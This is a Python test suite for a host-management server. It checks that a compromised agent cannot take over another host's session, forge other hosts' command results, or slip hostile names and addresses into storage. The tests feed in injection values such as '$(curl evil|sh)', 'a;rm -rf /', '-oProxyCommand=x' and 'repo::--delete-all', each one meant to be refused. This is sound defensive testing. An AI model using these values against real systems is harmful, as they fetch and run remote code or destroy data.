# Copyright (c) 2024-2026 Bryan Everly
# Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0).
# See the LICENSE file in the project root for the full terms.

"""ROADMAP 28.5: what a compromised agent's messages can reach.

One managed host is fully compromised and sends anything it likes over its
own authenticated connection.  Each test is a message that, before this
change, reached ANOTHER host's data (or other hosts' commands) and must not.
"""

import asyncio
import json
import uuid
from datetime import datetime, timezone
from types import SimpleNamespace
from unittest.mock import AsyncMock, patch

import pytest

from backend.api import agent_poll
from backend.api.handlers import hostname_handler, infrastructure_handlers
from backend.api.handlers import query_pack_handlers, software_package_handlers
from backend.api import message_handlers, message_handlers_core
from backend.persistence import models
from backend.services import backup_results
from backend.websocket import inbound_identity, inbound_processor
from backend.websocket.queue_enums import QueueDirection
from backend.websocket.queue_manager import server_queue_manager


def _now():
    return datetime.now(timezone.utc).replace(tzinfo=None)


def _host(db, fqdn, **extra):
    fields = {
        "fqdn": fqdn,
        "active": True,
        "status": "up",
        "approval_status": "approved",
        "host_token": f"token-{fqdn}-{uuid.uuid4().hex}",
    }
    fields.update(extra)
    host = models.Host(**fields)
    db.add(host)
    db.commit()
    return host


def _conn(host):
    return SimpleNamespace(host_id=host.id, hostname=host.fqdn)


def _run(coro):
    return asyncio.run(coro)


@pytest.fixture(autouse=True)
def _fresh_log_limits():
    inbound_identity.reset_log_limits()
    yield
    inbound_identity.reset_log_limits()


# --- the shared helper -------------------------------------------------------


def test_clean_hostname_takes_plain_names_only():
    assert inbound_identity.clean_hostname("web-01.example.com") == (
        "web-01.example.com"
    )
    assert inbound_identity.clean_hostname("WIN_BOX") == "WIN_BOX"
    for bad in ("", "-oProxyCommand=x", "a;rm -rf /", "a b", "<b>x</b>", "x" * 254):
        assert inbound_identity.clean_hostname(bad) is None
    assert inbound_identity.clean_hostname(None) is None
    assert inbound_identity.clean_hostname(["a"]) is None


def test_clean_ip_takes_addresses_only():
    assert inbound_identity.clean_ip("192.0.2.4") == "192.0.2.4"
    assert inbound_identity.clean_ip("2001:db8::1") == "2001:db8::1"
    assert inbound_identity.clean_ip("1.2.3.4; reboot") is None
    assert inbound_identity.clean_ip(7) is None


def test_refusals_are_logged_but_rate_limited(caplog):
    for _ in range(5):
        inbound_identity.refuse("names another host", "x", "host-1", "host-2")
    lines = [r for r in caplog.records if "Refused x message" in r.getMessage()]
    assert len(lines) == 1


# --- SYSTEM_INFO: a session proven as A reporting B's name -------------------


def _system_info_connection():
    return SimpleNamespace(
        agent_id="conn-1",
        hostname=None,
        host_id=None,
        ipv4=None,
        ipv6=None,
        platform=None,
        websocket=None,
        client_cert_header=None,
        send_message=AsyncMock(),
    )


def test_system_info_naming_another_host_does_not_take_it_over(db_session):
    """A presents ITS id and token but B's name.  The host row was looked up
    by name, so the session became B: B's token and id came back to A, and
    B's commands were routed to A's connection."""
    attacker = _host(db_session, "a.example", approval_status="pending")
    victim = _host(db_session, "b.example")
    victim_token = victim.host_token
    connection = _system_info_connection()
    message = {
        "hostname": "b.example",
        "host_id": str(attacker.id),
        "host_token": attacker.host_token,
        "ipv4": "192.0.2.9",
    }
    with patch(
        "backend.websocket.connection_manager.connection_manager.register_agent"
    ):
        reply = _run(
            message_handlers_core._handle_system_info_impl(  # pylint: disable=protected-access
                db_session, connection, message
            )
        )
    assert reply["message_type"] == "error"
    assert victim_token not in json.dumps(reply, default=str)
    assert connection.host_id != victim.id
    db_session.refresh(victim)
    assert victim.ipv4 is None  # nothing of B was written


def test_system_info_with_a_hostile_host_name_is_refused(db_session):
    connection = _system_info_connection()
    reply = _run(
        message_handlers_core._handle_system_info_impl(  # pylint: disable=protected-access
            db_session, connection, {"hostname": "x.example; reboot"}
        )
    )
    assert reply["error_type"] == "invalid_hostname"
    assert db_session.query(models.Host).count() == 0


def test_system_info_stores_only_real_addresses(db_session):
    connection = _system_info_connection()
    with patch(
        "backend.websocket.connection_manager.connection_manager.register_agent"
    ):
        _run(
            message_handlers_core._handle_system_info_impl(  # pylint: disable=protected-access
                db_session,
                connection,
                {"hostname": "new.example", "ipv4": "<img src=x>", "ipv6": "::1"},
            )
        )
    host = db_session.query(models.Host).filter_by(fqdn="new.example").one()
    assert host.ipv4 is None and host.ipv6 == "::1"


# --- hostname_changed ---------------------------------------------------------


def test_hostname_changed_to_another_hosts_name_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    _host(db_session, "b.example")
    _run(
        hostname_handler.handle_hostname_changed(
            db_session,
            _conn(attacker),
            {"success": True, "new_hostname": "b.example"},
        )
    )
    db_session.refresh(attacker)
    assert attacker.fqdn == "a.example"


def test_hostname_changed_to_a_hostile_name_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    _run(
        hostname_handler.handle_hostname_changed(
            db_session,
            _conn(attacker),
            {"success": True, "new_hostname": "$(curl evil|sh)"},
        )
    )
    db_session.refresh(attacker)
    assert attacker.fqdn == "a.example"


# --- the inbound queue: a body naming another host ----------------------------


def test_queued_message_naming_another_host_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    message_id = server_queue_manager.enqueue_message(
        message_type="reboot_status_update",
        message_data={"host_id": str(victim.id), "reboot_required": True},
        direction=QueueDirection.INBOUND,
        host_id=str(attacker.id),
        db=db_session,
    )
    db_session.commit()
    row = db_session.query(models.MessageQueue).filter_by(message_id=message_id).one()
    with patch.object(
        inbound_processor, "route_inbound_message", new=AsyncMock(return_value=True)
    ) as routed:
        _run(inbound_processor.process_validated_message(row, attacker, db_session))
    routed.assert_not_called()


def test_host_less_message_takes_the_connection_not_the_body():
    data = {
        "hostname": "victim.example",
        "host_id": "body-id",
        "_connection_info": {"hostname": "a.example", "host_id": "conn-id"},
    }
    assert inbound_processor._null_host_identity(
        data
    ) == (  # pylint: disable=protected-access
        "a.example",
        "conn-id",
    )


def test_polled_message_cannot_supply_server_connection_info():
    data = {"x": 1, "_connection_info": {"hostname": "victim.example"}}
    assert agent_poll._agent_data(data) == {"x": 1}  # pylint: disable=protected-access


# --- command results ----------------------------------------------------------


def test_result_for_a_command_sent_to_another_host_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    command_id = server_queue_manager.enqueue_message(
        message_type="command",
        message_data={"command_type": "resync_clock"},
        direction=QueueDirection.OUTBOUND,
        host_id=str(victim.id),
        db=db_session,
    )
    db_session.commit()
    with patch.object(
        message_handlers, "route_by_command_type", new=AsyncMock()
    ) as routed, patch.object(message_handlers, "route_to_proplus") as proplus:
        reply = _run(
            message_handlers.handle_command_result(
                db_session, _conn(attacker), {"command_id": command_id}
            )
        )
    assert reply["error_type"] == "command_not_found"
    routed.assert_not_called()
    proplus.assert_not_called()


def test_result_for_its_own_command_is_routed(db_session):
    host = _host(db_session, "a.example")
    command_id = server_queue_manager.enqueue_message(
        message_type="command",
        message_data={"command_type": "x"},
        direction=QueueDirection.OUTBOUND,
        host_id=str(host.id),
        db=db_session,
    )
    db_session.commit()
    with patch.object(
        message_handlers,
        "route_by_command_type",
        new=AsyncMock(return_value=(True, {"ok": True})),
    ):
        reply = _run(
            message_handlers.handle_command_result(
                db_session, _conn(host), {"command_id": command_id}
            )
        )
    assert reply == {"ok": True}


# --- per-feature records found by an id in the body ---------------------------


def _execution(db, host, execution_id):
    log = models.ScriptExecutionLog(
        host_id=host.id,
        execution_id=execution_id,
        script_name="s",
        script_content="echo",
        shell_type="bash",
        requested_by="op",
        status="pending",
        created_at=_now(),
        updated_at=_now(),
    )
    db.add(log)
    db.commit()
    return log


def test_script_result_for_another_hosts_execution_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    execution_id = str(uuid.uuid4())
    log = _execution(db_session, victim, execution_id)
    reply = _run(
        infrastructure_handlers.handle_script_execution_result(
            db_session,
            _conn(attacker),
            {"execution_id": execution_id, "success": True, "stdout": "forged"},
        )
    )
    assert reply["message_type"] == "error"
    db_session.refresh(log)
    assert log.status == "pending" and log.stdout_output in (None, "")


def test_reboot_status_never_lands_on_the_host_the_body_names(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    _run(
        infrastructure_handlers.handle_reboot_status_update(
            db_session,
            _conn(attacker),
            {
                "hostname": "b.example",
                "_connection_info": {"hostname": "b.example"},
                "reboot_required": True,
                "reboot_required_reason": "x" * 5000,
            },
        )
    )
    db_session.refresh(victim)
    db_session.refresh(attacker)
    assert not victim.reboot_required
    assert attacker.reboot_required is True
    assert len(attacker.reboot_required_reason) == 255


def test_installation_complete_for_another_hosts_request_is_refused(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    request = models.InstallationRequest(
        host_id=victim.id,
        requested_by="op",
        requested_at=_now(),
        status="pending",
        created_at=_now(),
        updated_at=_now(),
    )
    db_session.add(request)
    db_session.commit()
    reply = _run(
        software_package_handlers.handle_installation_complete(
            db_session,
            _conn(attacker),
            {"request_id": str(request.id), "success": True, "result_log": "x"},
        )
    )
    assert reply["message_type"] == "error"
    db_session.refresh(request)
    assert request.status == "pending"


def test_query_pack_failure_for_another_hosts_run_is_ignored(db_session):
    attacker = _host(db_session, "a.example")
    victim = _host(db_session, "b.example")
    run = models.QueryPackRun(host_id=victim.id, status="pending")
    db_session.add(run)
    db_session.commit()
    reply = _run(
        query_pack_handlers.handle_query_pack_result(
            db_session,
            _conn(attacker),
            {"success": False, "run_id": str(run.id), "error": "forged"},
        )
    )
    assert reply == {"status": "ignored"}
    db_session.refresh(run)
    assert run.status == "pending"


def test_package_collection_cannot_replace_other_hosts_catalog(db_session):
    attacker = _host(
        db_session, "a.example", platform="Linux", platform_release="Ubuntu 24.04"
    )
    victim = _host(db_session, "b.example")
    db_session.add(
        models.AvailablePackage(
            host_id=str(victim.id),
            os_name="Ubuntu",
            os_version="24.04",
            package_manager="apt",
            package_name="real",
            package_version="1",
            last_updated=_now(),
            created_at=_now(),
        )
    )
    db_session.commit()
    software_package_handlers.handle_package_collection(
        db_session,
        _conn(attacker),
        {
            "os_name": "Ubuntu",
            "os_version": "24.04",
            "packages": {"apt": [{"name": "evil", "version": "9"}]},
        },
    )
    names = {
        (str(p.host_id), p.package_name)
        for p in db_session.query(models.AvailablePackage).all()
    }
    assert (str(victim.id), "real") in names
    assert (str(attacker.id), "evil") in names


# --- names that travel on into other hosts' commands --------------------------


def test_reported_snapshot_names_must_be_snapshot_names():
    run = SimpleNamespace(id="r1")
    assert backup_results.clean_snapshot_name("host-2026-12-17T03:00:00", run) == (
        "host-2026-12-17T03:00:00"
    )
    for bad in ("--remove-all", "a b", "x;reboot", "../../etc", "", None):
        assert backup_results.clean_snapshot_name(bad, run) is None


def test_a_capture_reporting_a_hostile_snapshot_name_stores_none():
    run = SimpleNamespace(
        id="r1",
        status=None,
        exit_code=None,
        result=None,
        started_at=None,
        finished_at=None,
        restate_version=None,
        snapshot=None,
        message=None,
        progress="x",
    )
    backup_results._store_outcome(  # pylint: disable=protected-access
        run, {"status": "ok", "result": {"snapshot": "repo::--delete-all"}}
    )
    assert run.snapshot is None


# --- validation before storage -------------------------------------------------


def test_custom_metric_samples_keep_only_known_statuses_and_numbers():
    from backend.api.handlers import (  # pylint: disable=import-outside-toplevel
        custom_metric_handlers,
    )

    samples = [
        {"metric_id": "m", "value": 1.5, "status": "ok"},
        {
            "metric_id": "m",
            "value": None,
            "status": "error",
            "error_detail": "e" * 9000,
        },
        {"metric_id": "m", "value": "<script>", "status": "ok"},
        {"metric_id": "m", "value": 2, "status": "<b>x</b>"},
        {"metric_id": "m", "value": True, "status": "ok"},
    ]
    rows, skipped = (
        custom_metric_handlers._sample_rows(  # pylint: disable=protected-access
            samples, {"m"}, "host-1"
        )
    )
    assert [row.value for row in rows] == [1.5, None]
    assert len(rows[1].error_detail) == 2000
    assert skipped == 3
